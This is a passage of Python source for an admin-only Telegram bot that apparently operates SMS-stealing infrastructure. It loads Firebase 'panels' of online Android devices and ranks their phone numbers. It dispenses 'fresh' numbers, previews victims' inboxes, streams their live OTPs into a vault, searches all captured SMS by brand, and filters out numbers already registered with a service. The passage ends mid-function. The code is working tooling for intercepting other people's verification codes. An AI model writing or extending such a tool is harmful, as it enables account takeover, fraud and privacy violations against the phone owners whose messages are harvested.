    kb.add(ib("⚡ Extract Filtered", "extract_fresh", "success"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def send_service_radar(chat_id: int, message_id: Optional[int] = None):
    if LAST_SCAN_TIME == 0.0 and not IS_SCANNING and ENGINE_INSTANCE:
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=45)
        except Exception:
            pass
    top_services = compute_service_radar(hours_back=24, top_n=10)
    lines = [
        "🏷 <b>SERVICE RADAR (TOP ACTIVE SENDERS - 24H)</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"<i>Scanned across {STATS['total_online_raw']} online devices:</i>\n",
    ]
    kb = types.InlineKeyboardMarkup(row_width=2)
    if not top_services:
        lines.append("<i>Abhi tak sender stats available nahi hain — 🔄 Re-Scan Online run karein.</i>")
    else:
        for i, (svc, cnt) in enumerate(top_services, 1):
            lines.append(f"<b>{i}.</b> <code>{html.escape(svc)}</code> — <b>{cnt}</b> online numbers")
            if i <= 6:
                kb.add(
                    ib(f"🚫 Exclude {svc[:10]}", f"qflt:exclude:{svc[:14]}", "danger"),
                    ib(f"✅ Only {svc[:10]}", f"qflt:only:{svc[:14]}", "success")
                )
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb.add(ib("🎯 Filter Rules", "filter_menu", "primary"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def send_rank_browser(chat_id: int, page: int = 0, message_id: Optional[int] = None):
    if LAST_SCAN_TIME == 0.0 and not IS_SCANNING and ENGINE_INSTANCE:
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=45)
        except Exception:
            pass

    with DATA_LOCK:
        total = len(RANKED_DEVICES)
        per_page = 10
        total_pages = max(1, (total + per_page - 1) // per_page)
        page = max(0, min(page, total_pages - 1))
        chunk = list(RANKED_DEVICES[page * per_page : (page + 1) * per_page])

    if not chunk:
        safe_edit_or_send(
            chat_id, message_id,
            f"⚠️ <b>No matching online numbers found.</b>\n🟢 Raw Online: <code>{STATS['total_online_raw']}</code> | 🧹 Filtered: <code>{STATS['filtered_out']}</code>"
        )
        return

    lines = [
        f"🏆 <b>LIVE RANK BROWSER (Page {page+1}/{total_pages})</b>",
        f"🟢 <b>Total Live:</b> <b>{total}</b> | 🎯 <i>{get_active_filters_summary()}</i>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    for idx, dev in enumerate(chunk, page * per_page + 1):
        rel, exact = format_msg_time(dev.get("last_msg_ts", 0.0))
        v = dev.get("vitality", {})
        lines.append(
            f"<b>{idx}.</b> <code>{dev['phone']}</code> | {html.escape(str(v.get('carrier', 'N/A')))} | 🔋 {html.escape(str(v.get('battery', 'N/A')))}\n"
            f"   🕒 <code>{exact} ({rel})</code>"
        )
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")

    kb = types.InlineKeyboardMarkup(row_width=3)
    nav = []
    if page > 0:
        nav.append(ib("⬅️ Prev", f"rpage:{page-1}", "primary"))
    nav.append(ib(f"📄 {page+1}/{total_pages}", "noop", "primary"))
    if page + 1 < total_pages:
        nav.append(ib("Next ➡️", f"rpage:{page+1}", "primary"))
    kb.add(*nav)
    kb.add(
        ib("⚡ Extract #1", "extract_fresh", "success"),
        ib("📦 Batch 5", "extract_batch_5", "success"),
        ib("📥 Export .txt", "export_live_txt", "primary")
    )
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def send_panels_and_settings_hub(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        panels_cnt = len(STORE.get("panels", []))
        prewarm_t = STORE.get("prewarm_target", 25)
        conc = STORE.get("concurrency", 300)
        multi_s = STORE.get("multi_stream", True)
        auto_st = STORE.get("auto_stream", False)
        auto_pw = STORE.get("auto_prewarm", True)
        tout = int(STORE.get("stream_timeout_min", 15) or 0)

    txt = (
        "📂 <b>PANELS &amp; ENGINE SETTINGS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📂 <b>Total Panels:</b> <code>{panels_cnt}</code> (🟢 {STATS['alive_panels']} Alive | 🔒 {STATS['locked_panels']} Locked)\n"
        f"⚡ <b>Buffer Size:</b> <code>{prewarm_t}</code> | 🚀 <b>Concurrency:</b> <code>{conc}</code>\n"
        f"🔥 <b>Auto-Stream on Extract:</b> {'🟢 ON' if auto_st else '⚪ OFF'}\n"
        f"🔀 <b>Multi-Stream:</b> {'🟢 ON' if multi_s else '⚪ OFF'} | ⏱ <b>Idle Expire:</b> <code>{tout}m</code>\n"
        f"🔁 <b>Auto Background Scan:</b> {'🟢 ON' if auto_pw else '⚪ OFF'} | 🚫 <b>Used:</b> <code>{len(USED_NUMBERS)}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib(f"📂 View Panels ({panels_cnt})", "view_panels", "primary"),
        ib("➕ Add Panels", "add_panel", "success")
    )
    kb.add(
        ib("🔥 Auto-Stream: ON" if auto_st else "🔥 Auto-Stream: OFF", "toggle_auto_stream", "success" if auto_st else "primary"),
        ib("🔀 Multi-Stream: ON" if multi_s else "🔀 Multi-Stream: OFF", "toggle_multi_stream", "success" if multi_s else "primary")
    )
    kb.add(
        ib(f"⚡ Buffer: {prewarm_t}", "cycle_prewarm_target", "primary"),
        ib(f"🚀 Conc: {conc}", "cycle_concurrency", "primary")
    )
    kb.add(
        ib(f"⏱ Expire: {tout}m", "cycle_stream_timeout", "primary"),
        ib("🔁 Auto Scan: ON" if auto_pw else "🔁 Auto Scan: OFF", "toggle_auto_prewarm", "success" if auto_pw else "danger")
    )
    if LOCKED_PANELS:
        kb.add(
            ib(f"🧹 Remove Locked ({len(LOCKED_PANELS)})", "prune_locked_panels", "danger"),
            ib(f"🗑 Clear Used ({len(USED_NUMBERS)})", "clear_used", "danger")
        )
    else:
        kb.add(
            ib(f"🗑 Clear Used ({len(USED_NUMBERS)})", "clear_used", "danger"),
            ib("🏠 Dashboard", "main_menu", "primary")
        )
    safe_edit_or_send(chat_id, message_id, txt, reply_markup=kb)


def send_panels_list_message(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        panels = list(STORE.get("panels", []))
    total = len(panels)
    if total == 0:
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("➕ Add Panel", "add_panel", "success"))
        safe_edit_or_send(chat_id, message_id, "📂 <b>No panels loaded yet.</b>", reply_markup=kb)
        return

    shown = panels[:25]
    txt = (
        f"📂 <b>Loaded Panels ({total} Total)</b>\n"
        f"🟢 <b>Alive:</b> <code>{STATS['alive_panels']}</code> | 🔒 <b>Locked (423):</b> <code>{STATS['locked_panels']}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
    )
    for idx, p in enumerate(shown, 1):
        base, _ = _parse_panel_entry(p)
        badge = "🔒" if base in LOCKED_PANELS else "🟢"
        txt += f"<b>{idx}.</b> {badge} <code>{html.escape(base)}</code>\n"
    if total > 25:
        txt += f"\n<i>...aur {total - 25} panels loaded hain.</i>"

    kb = types.InlineKeyboardMarkup(row_width=2)
    if LOCKED_PANELS:
        kb.add(ib(f"🧹 Remove Locked ({len(LOCKED_PANELS)})", "prune_locked_panels", "danger"), ib("🗑 Clear All", "clear_panels_prompt", "danger"))
    else:
        kb.add(ib("➕ Add More", "add_panel", "success"), ib("🗑 Clear All", "clear_panels_prompt", "danger"))
    kb.add(ib("🔙 Back to Settings", "settings_menu", "primary"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, txt, reply_markup=kb)


def send_claimed_and_vault_menu(chat_id: int, message_id: Optional[int] = None, tab: str = "claimed"):
    if tab == "vault":
        with DATA_LOCK:
            vault = list(OTP_VAULT[:12])
        lines = [
            f"🔑 <b>LIVE OTP VAULT ({len(OTP_VAULT)} Caught)</b>",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        ]
        if not vault:
            lines.append("<i>Abhi tak koi live OTP stream se catch nahi hua.</i>")
        else:
            for i, v in enumerate(vault, 1):
                otp_s = f"<code>{html.escape(v['otp'])}</code>" if v.get("otp") else "<i>SMS</i>"
                lines.append(
                    f"<b>{i}.</b> <code>{html.escape(v['phone'])}</code> | {otp_s} [{html.escape(v.get('sender', ''))}]\n"
                    f"   🕒 <i>{html.escape(v.get('ts_ist', ''))}</i> — {html.escape(v.get('body', '')[:55])}"
                )
        lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib(f"📋 Claimed Pool ({len(CLAIMED_POOL)})", "menu_claimed", "primary"), ib("📥 Export OTPs", "export_otps_txt", "success"))
        safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)
        return

    with DATA_LOCK:
        claimed = list(CLAIMED_POOL[:10])
    if not claimed:
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib(f"🔑 OTP Vault ({len(OTP_VAULT)})", "menu_otp_vault", "primary"), ib("⚡ Extract Fresh", "extract_fresh", "success"))
        safe_edit_or_send(chat_id, message_id, "📋 <b>MY CLAIMED POOL</b>\n━━━━━━━━━━━━━━━━━━━━━━\nKoi claimed number nahi hai abhi.", reply_markup=kb)
        return

    lines = [
        f"📋 <b>MY CLAIMED POOL ({len(CLAIMED_POOL)})</b> | 🔑 <b>OTPs:</b> <code>{len(OTP_VAULT)}</code>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    kb = types.InlineKeyboardMarkup(row_width=2)
    for i, c in enumerate(claimed, 1):
        p = c["phone"]
        v = c.get("vitality", {})
        badge = v.get("badge", "🟢 Online")
        cmin = int(max(0, time.time() - c.get("claimed_at", time.time())) / 60)
        cstr = f"{cmin}m ago" if cmin > 0 else "just now"
        lines.append(f"<b>{i}.</b> <code>{p}</code> — {badge} <i>({cstr})</i>")
        tid = register_target(c)
        kb.add(ib(f"📱 {p}", f"manage:{tid}", "primary"), ib("⚡ Stream OTP", f"stream:{tid}", "success"))

    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb.add(ib(f"🔑 OTP Vault ({len(OTP_VAULT)})", "menu_otp_vault", "success"), ib("🔄 Refresh Status", "refresh_claimed", "primary"))
    kb.add(ib("🗑 Clear Claimed", "clear_claimed_confirm", "danger"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def _pop_next_fresh_candidate() -> Optional[Dict[str, Any]]:
    with DATA_LOCK:
        while PREWARMED_QUEUE:
            item = PREWARMED_QUEUE.pop(0)
            if item.get("phone") not in USED_NUMBERS:
                return item
        while RANKED_DEVICES:
            item = RANKED_DEVICES.pop(0)
            if item.get("phone") not in USED_NUMBERS:
                return item
    return None


def dispense_fresh_number(chat_id: int):
    if not STORE.get("panels"):
        safe_send_message(chat_id, "❌ Pehle Firebase panels load karein (<b>📂 Panels &amp; Settings → ➕ Add Panels</b>).", parse_mode="HTML")
        return

    candidate = _pop_next_fresh_candidate()
    if candidate is None and ENGINE_INSTANCE and ENGINE_LOOP:
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=45)
        except Exception:
            pass
        candidate = _pop_next_fresh_candidate()

    if not candidate:
        safe_send_message(
            chat_id,
            f"⚠️ <b>No matching online numbers available right now.</b>\n"
            f"🟢 Raw Online: <code>{STATS['total_online_raw']}</code> | 🧹 Blocked: <code>{STATS['filtered_out']}</code>\n"
            f"🎯 Filters: <i>{get_active_filters_summary()}</i>",
            parse_mode="HTML"
        )
        return

    phone = candidate["phone"]
    cid = candidate["cid"]
    panel = candidate["panel"]
    last_ts = candidate.get("last_msg_ts", 0.0)
    sms_count = candidate.get("sms_count", 0)
    vitality = candidate.get("vitality", {"badge": "🟢 Online", "battery": "N/A", "model": "Android", "carrier": "N/A"})
    rel_time, exact_time = format_msg_time(last_ts)

    # Preview latest 2 SMS cleanly on the card itself
    pmsgs = candidate.get("parsed_msgs", [])[:2]
    preview_lines = []
    for _, _, s_name, b_txt, _ in pmsgs:
        preview_lines.append(f"  • <b>[{html.escape(s_name[:16])}]</b> {html.escape(b_txt[:52])}...")
    preview_block = "\n" + "\n".join(preview_lines) if preview_lines else "  • <i>No recent valid SMS</i>"

    STATS["dispensed"] += 1
    persist_used_number(phone)
    rebuild_filtered_pools_from_cache()

    claimed_entry = {
        "phone": phone,
        "cid": cid,
        "panel": panel,
        "panel_entry": candidate.get("panel_entry", panel),
        "sms_subpath": candidate.get("sms_subpath", "messages"),
        "claimed_at": time.time(),
        "vitality": vitality,
    }
    persist_claimed_entry(claimed_entry)
    tid = register_target(claimed_entry)

    auto_started = ""
    if STORE.get("auto_stream", False):
        tid = start_stream_for_target(claimed_entry, chat_id)
        auto_started = "\n🔥 <i>Auto-Stream Started Live!</i>"

    text = (
        "📱 <b>FRESH ONLINE NUMBER ASSIGNED</b> ⚡\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📞 <b>Phone:</b> <code>{html.escape(phone)}</code> <i>(Tap to Copy)</i>\n"
        f"💓 <b>Health:</b> <code>{html.escape(vitality['badge'])}</code> | 🔋 <code>{html.escape(str(vitality.get('battery', 'N/A')))}</code>\n"
        f"📶 <b>Carrier:</b> <code>{html.escape(str(vitality.get('carrier', 'N/A')))}</code> | 📱 <code>{html.escape(str(vitality.get('model', 'Android')))}</code>\n"
        f"🕒 <b>Last SMS (IST):</b> <code>{exact_time} ({rel_time})</code> | 📊 <code>{sms_count} msgs</code>\n"
        f"💬 <b>Inbox Preview:</b>{preview_block}\n"
        f"🟢 <b>Live Left:</b> <code>{STATS['total_live_numbers']}</code> | 🎯 <i>{get_active_filters_summary()}</i>"
        f"{auto_started}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    if STORE.get("auto_stream", False):
        kb.add(ib("⏹ Stop Stream", f"stop_one:{tid}", "danger"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
    else:
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
    kb.add(ib("💓 Re-Check", f"check:{tid}", "primary"), ib("🔄 Next Fresh Number", "extract_fresh", "success"))
    safe_send_message(chat_id, text, parse_mode="HTML", reply_markup=kb)


def dispense_batch_numbers(chat_id: int, count: int = 5):
    if not STORE.get("panels"):
        safe_send_message(chat_id, "❌ Pehle Firebase panels load karein.", parse_mode="HTML")
        return

    batch: List[Dict[str, Any]] = []
    for _ in range(count):
        c = _pop_next_fresh_candidate()
        if not c:
            break
        batch.append(c)

    if not batch and ENGINE_INSTANCE and ENGINE_LOOP:
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=45)
        except Exception:
            pass
        for _ in range(count):
            c = _pop_next_fresh_candidate()
            if not c:
                break
            batch.append(c)

    if not batch:
        safe_send_message(chat_id, "⚠️ <b>No live online numbers left for batch.</b>", parse_mode="HTML")
        return

    tids: List[str] = []
    lines = [
        f"📦 <b>BATCH {len(batch)} FRESH ONLINE NUMBERS</b> ⚡",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    for idx, c in enumerate(batch, 1):
        ph = c["phone"]
        v = c.get("vitality", {})
        rel, exact = format_msg_time(c.get("last_msg_ts", 0.0))
        STATS["dispensed"] += 1
        persist_used_number(ph)
        ce = {
            "phone": ph,
            "cid": c["cid"],
            "panel": c["panel"],
            "panel_entry": c.get("panel_entry", c["panel"]),
            "sms_subpath": c.get("sms_subpath", "messages"),
            "claimed_at": time.time(),
            "vitality": v,
        }
        persist_claimed_entry(ce)
        tid = register_target(ce)
        tids.append(tid)
        lines.append(
            f"<b>{idx}.</b> <code>{ph}</code> | {html.escape(str(v.get('carrier', 'N/A')))} | 🔋 {html.escape(str(v.get('battery', 'N/A')))}\n"
            f"   🕒 <code>{exact} ({rel})</code>"
        )

    rebuild_filtered_pools_from_cache()
    lines.append(f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n🟢 <b>Remaining Live:</b> <code>{STATS['total_live_numbers']}</code>")

    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib(f"🔥 Stream All {len(batch)} OTPs", f"streambatch:{','.join(tids)}", "success"),
        ib("📦 Extract Another 5", "extract_batch_5", "primary")
    )
    safe_send_message(chat_id, "\n".join(lines), parse_mode="HTML", reply_markup=kb)


# ─── ADMIN GATE & HANDLERS ───────────────────────────────────────────────────
def check_admin_access(message_or_call) -> bool:
    uid = message_or_call.from_user.id
    if uid != ADMIN_USER_ID:
        chat_id = message_or_call.chat.id if hasattr(message_or_call, "chat") else message_or_call.message.chat.id
        if hasattr(message_or_call, "id") and hasattr(message_or_call, "data"):
            try:
                bot.answer_callback_query(message_or_call.id, "⛔ Admin only.", show_alert=True)
            except Exception:
                pass
        safe_send_message(chat_id, f"⛔ <b>Access Denied!</b> Admin (<code>{ADMIN_USER_ID}</code>) only.", parse_mode="HTML")
        return False
    return True


@bot.message_handler(commands=["start", "menu", "help"])
def start_command(message):
    if not check_admin_access(message):
        return
    global CURRENT_CHAT_ID
    chat_id = message.chat.id
    CURRENT_CHAT_ID = chat_id
    STORE["last_chat_id"] = chat_id
    save_store()
    pop_state(message.from_user.id)
    send_dashboard(chat_id, attach_reply_kb=True)


@bot.message_handler(commands=["extract", "batch", "rank", "search", "services", "rescan", "stop", "bigbon", "claimed", "vault", "filters", "panels"])
def quick_commands(message):
    if not check_admin_access(message):
        return
    chat_id = message.chat.id
    parts = (message.text or "").split(None, 1)
    cmd = parts[0].lower()
    arg = parts[1].strip() if len(parts) > 1 else ""

    if cmd == "/extract":
        dispense_fresh_number(chat_id)
    elif cmd == "/batch":
        dispense_batch_numbers(chat_id, 5)
    elif cmd == "/rank":
        send_rank_browser(chat_id, 0)
    elif cmd == "/services":
        send_service_radar(chat_id)
    elif cmd == "/search":
        if arg:
            _render_search_results(chat_id, arg)
        else:
            set_state(message.from_user.id, step="global_search")
            safe_send_message(chat_id, "🔍 <b>Send keyword, sender, or phone to search across all online devices:</b>", parse_mode="HTML")
    elif cmd == "/claimed":
        send_claimed_and_vault_menu(chat_id, tab="claimed")
    elif cmd == "/vault":
        send_claimed_and_vault_menu(chat_id, tab="vault")
    elif cmd == "/filters":
        send_filter_menu_message(chat_id)
    elif cmd == "/panels":
        send_panels_list_message(chat_id)
    elif cmd == "/bigbon":
        STORE["bigbon_filter"] = not STORE.get("bigbon_filter", False)
        save_store()
        rebuild_filtered_pools_from_cache()
        send_filter_menu_message(chat_id)
    elif cmd == "/rescan":
        _trigger_interactive_rescan(chat_id)
    elif cmd == "/stop":
        _stop_all_streams_clean(chat_id)


def _stop_all_streams_clean(chat_id: int):
    stopped = 0
    for sinfo in list(ACTIVE_STREAMS.values()):
        t = sinfo.get("task")
        if t and not t.done() and ENGINE_LOOP:
            ENGINE_LOOP.call_soon_threadsafe(t.cancel)
            stopped += 1
    ACTIVE_STREAMS.clear()
    safe_send_message(chat_id, f"⏹ <b>Stopped {stopped} active stream(s).</b>", parse_mode="HTML", reply_markup=get_reply_keyboard())


def _trigger_interactive_rescan(chat_id: int):
    if IS_SCANNING:
        safe_send_message(chat_id, "⏳ <b>Online scan already chal raha hai — Live Radar dekhein!</b>", parse_mode="HTML")
        return
    msg = safe_send_message(chat_id, "🔄 <b>Starting Online-Only Sweep...</b>\n<code>[▱▱▱▱▱▱▱▱▱▱] 0%</code>", parse_mode="HTML")
    mid = msg.message_id if msg else None

    def _runner():
        if not ENGINE_INSTANCE or not ENGINE_LOOP:
            return
        fut = asyncio.run_coroutine_threadsafe(ENGINE_INSTANCE.scan_and_rank_all_devices(), ENGINE_LOOP)
        last_txt = ""
        while not fut.done():
            time.sleep(2.5)
            if fut.done():
                break
            done = SCAN_PROGRESS.get("done", 0)
            tot = max(1, SCAN_PROGRESS.get("total", 1))
            pct = min(99, int((done / tot) * 100))
            bar = "▰" * (pct // 10) + "▱" * (10 - (pct // 10))
            txt = (
                f"🔄 <b>{html.escape(SCAN_PROGRESS.get('phase', 'Scanning'))}</b>\n"
                f"<code>[{bar}] {pct}%</code> ({done}/{tot})\n"
                f"📡 <b>Online Found:</b> <code>{STATS['total_online_raw']}</code>"
            )
            if txt != last_txt and mid:
                last_txt = txt
                safe_edit_or_send(chat_id, mid, txt)
        try:
            fut.result()
            final_txt = (
                f"✅ <b>Online Scan Complete!</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"🟢 <b>TOTAL LIVE NUMBERS:</b> <b>{STATS['total_live_numbers']}</b>\n"
                f"📡 <b>Raw Online:</b> <code>{STATS['total_online_raw']}</code> | 🧹 <b>Filtered Out:</b> <code>{STATS['filtered_out']}</code>\n"
                f"📂 <b>Panels:</b> <code>{STATS['alive_panels']}</code> Alive | 🔒 <code>{STATS['locked_panels']}</code> Locked (423)\n"
                f"⏱ <b>Sweep Time:</b> <code>{LAST_SCAN_DURATION}s</code>"
            )
            safe_edit_or_send(chat_id, mid, final_txt, reply_markup=get_main_menu_keyboard())
        except Exception as ex:
            safe_edit_or_send(chat_id, mid, f"❌ Scan error: <code>{html.escape(str(ex))}</code>")

    threading.Thread(target=_runner, daemon=True).start()


def _render_search_results(chat_id: int, query_str: str):
    hits = search_global_online_cache(query_str, limit=10)
    if not hits:
        safe_send_message(
            chat_id,
            f"🔍 <b>Global Search:</b> <code>{html.escape(query_str)}</code>\n❌ Koi matching SMS/number online pool mein nahi mila.",
            parse_mode="HTML"
        )
        return
    lines = [
        f"🔍 <b>SEARCH HITS FOR:</b> <code>{html.escape(query_str)}</code> ({len(hits)})",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    kb = types.InlineKeyboardMarkup(row_width=2)
    for i, (dev, sender, snippet, ts_ms) in enumerate(hits, 1):
        ph = dev["phone"]
        rel, _ = format_msg_time(ts_ms)
        lines.append(
            f"<b>{i}.</b> <code>{ph}</code> — <b>[{html.escape(sender[:16])}]</b> <i>({rel})</i>\n"
            f"   💬 {html.escape(snippet)}"
        )
        tid = register_target(dev)
        kb.add(ib(f"⚡ Stream {ph}", f"stream:{tid}", "success"), ib(f"📩 Inbox {ph[-4:]}", f"fetch:{tid}", "primary"))
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    safe_send_message(chat_id, "\n".join(lines), parse_mode="HTML", reply_markup=kb)


@bot.message_handler(content_types=["document"])
def handle_document_upload(message):
    if not check_admin_access(message):
        return
    chat_id = message.chat.id
    user_id = message.from_user.id
    doc = message.document
    file_name = doc.file_name or "panels.txt"
    try:
        file_info = bot.get_file(doc.file_id)
        raw_bytes = bot.download_file(file_info.file_path)

        try:
            content = raw_bytes.decode("utf-8")
        except UnicodeDecodeError:
            content = raw_bytes.decode("latin-1", errors="ignore")

        added, dupes, total = _add_panels_from_text(content)
        pop_state(user_id)
        if added > 0 and ENGINE_INSTANCE:
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices())

        if total == 0:
            safe_send_message(chat_id, f"❌ No valid Firebase URLs found in <code>{html.escape(file_name)}</code>.", parse_mode="HTML")
        else:
            safe_send_message(
                chat_id,
                f"🎉 <b>Panels Loaded ({html.escape(file_name)}):</b> Found <code>{total}</code> | Added <code>{added}</code> | Dupes <code>{dupes}</code> | Total <code>{len(STORE['panels'])}</code>\n⚡ <i>Background online scan started.</i>",
                parse_mode="HTML",
                reply_markup=get_reply_keyboard()
            )
    except Exception as e:
        safe_send_message(chat_id, f"❌ File read error: <code>{html.escape(str(e))}</code>", parse_mode="HTML")


@bot.message_handler(func=lambda m: True)
def handle_text(message):
    if not check_admin_access(message):
        return
    global CURRENT_CHAT_ID
    user_id = message.from_user.id
    chat_id = message.chat.id
    CURRENT_CHAT_ID = chat_id
    raw_text = (message.text or "").strip()
    low = raw_text.lower()

    if low in ("🏠 main menu", "main menu", "menu", "back", "wapas", "cancel", "home", "🏠 dashboard"):
        pop_state(user_id)
        send_dashboard(chat_id, attach_reply_kb=True)
        return

    if raw_text.startswith("⚡ Extract Fresh Number") or raw_text.startswith("⚡ Extract Number"):
        pop_state(user_id)
        dispense_fresh_number(chat_id)
        return

    if raw_text == "📦 Extract 5 Batch":
        pop_state(user_id)
        dispense_batch_numbers(chat_id, 5)
        return

    if raw_text in ("📊 Live Rank Browser", "📊 Live Rank Top 10"):
        pop_state(user_id)
        send_rank_browser(chat_id, 0)
        return

    if raw_text == "🔍 Global SMS Search":
        set_state(user_id, step="global_search")
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("❌ Cancel", "main_menu", "danger"))
        safe_send_message(
            chat_id,
            "🔍 <b>GLOBAL ONLINE SMS SEARCH</b>\n\n"
            "Koi bhi <b>Sender, Brand, Keyword, ya Phone</b> likh kar bhejein (e.g. <code>BGCITY</code>, <code>Swiggy</code>, <code>Reward Code</code>):",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if raw_text in ("📋 My Claimed & OTPs", "📋 My Claimed Numbers"):
        pop_state(user_id)
        send_claimed_and_vault_menu(chat_id, tab="claimed")
        return

    if raw_text == "🎯 Filter Rules":
        pop_state(user_id)
        send_filter_menu_message(chat_id)
        return

    if raw_text == "🏷 Service Radar":
        pop_state(user_id)
        send_service_radar(chat_id)
        return

    if raw_text == "📡 Live Radar":
        pop_state(user_id)
        send_live_radar_message(chat_id)
        return

    if raw_text == "🔄 Re-Scan Online":
        pop_state(user_id)
        _trigger_interactive_rescan(chat_id)
        return

    if raw_text in ("📂 Panels & Settings", "⚙️ Settings", "📂 Panels"):
        pop_state(user_id)
        send_panels_and_settings_hub(chat_id)
        return

    if raw_text == "⏹ Stop Streams":
        pop_state(user_id)
        _stop_all_streams_clean(chat_id)
        return

    # State machine
    st = get_state(user_id)
    step = st.get("step")

    if step == "global_search":
        pop_state(user_id)
        _render_search_results(chat_id, raw_text)
        return

    if step == "filter_sender":
        if "|" in raw_text:
            s_part, m_part = raw_text.split("|", 1)
            sender_val = "*" if s_part.strip().lower() in ("", "*", "any", "all") else s_part.strip()
            msg_val = "*" if m_part.strip().lower() in ("", "*", "any", "all") else m_part.strip()
            set_state(user_id, step="filter_mode", sender=sender_val, msg=msg_val)
            _ask_filter_mode(chat_id, sender_val, msg_val)
            return

        sender_val = "*" if low in ("*", "any", "all") else raw_text
        set_state(user_id, step="filter_msg", sender=sender_val)
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Message (*)", "filter_any_msg", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(
            chat_id,
            f"✅ <b>Sender:</b> <code>{html.escape(sender_val)}</code>\n\n"
            "💬 <b>Step 2/3 — Message Keyword / Pattern likhein:</b>\n"
            "<i>Example: <code>OTP</code> ya <code>Reward Code, verify</code> ya <code>re:\\b\\d{7}\\b</code></i>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if step == "filter_msg":
        msg_val = "*" if low in ("*", "any", "all") else raw_text
        sender_val = st.get("sender", "*")
        set_state(user_id, step="filter_mode", sender=sender_val, msg=msg_val)
        _ask_filter_mode(chat_id, sender_val, msg_val)
        return

    if "firebaseio.com" in low or "firebasedatabase.app" in low or "?s=" in low:
        added, dupes, total = _add_panels_from_text(raw_text)
        pop_state(user_id)
        if added > 0 and ENGINE_INSTANCE:
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices())
        safe_send_message(
            chat_id,
            f"✅ <b>Panels Added:</b> <code>{added}</code> (Dupes: {dupes} | Total: <code>{len(STORE['panels'])}</code>)",
            parse_mode="HTML",
            reply_markup=get_reply_keyboard()
        )
        return

    ph = clean_phone(raw_text)
    if ph and len(re.sub(r"\D", "", raw_text)) <= 13:
        target = None
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                target = _run_async(ENGINE_INSTANCE.lookup_phone_across_cache(ph), timeout=10)
            except Exception:
                pass
        if target:
            tid = register_target(target)
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
            kb.add(ib("💓 Live Health", f"check:{tid}", "primary"))
            safe_send_message(
                chat_id,
                f"📱 <b>NUMBER FOUND:</b> <code>{ph}</code>\n"
                f"💓 <b>Health:</b> <code>{html.escape(target.get('vitality', {}).get('badge', 'Online'))}</code>\n"
                f"🌐 <b>Panel:</b> <code>{html.escape(target['panel'])}</code>",
                parse_mode="HTML",
                reply_markup=kb
            )
        else:
            safe_send_message(
                chat_id,
                f"❌ Number <code>{ph}</code> online cache mein nahi mila. <b>🔄 Re-Scan Online</b> dabakar refresh karein.",
                parse_mode="HTML"
            )
        return

    send_dashboard(chat_id, attach_reply_kb=True)


def _ask_filter_mode(chat_id: int, sender_val: str, msg_val: str):
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(ib("🚫 EXCLUDE Numbers Matching This (Virgin/Fresh Mode)", "save_rule:exclude", "danger"))
    kb.add(ib("✅ ONLY MATCH Numbers Having This SMS", "save_rule:only", "success"))
    kb.add(ib("❌ Cancel", "filter_menu", "primary"))
    safe_send_message(
        chat_id,
        "🎯 <b>Step 3/3 — Action Select Karein:</b>\n"
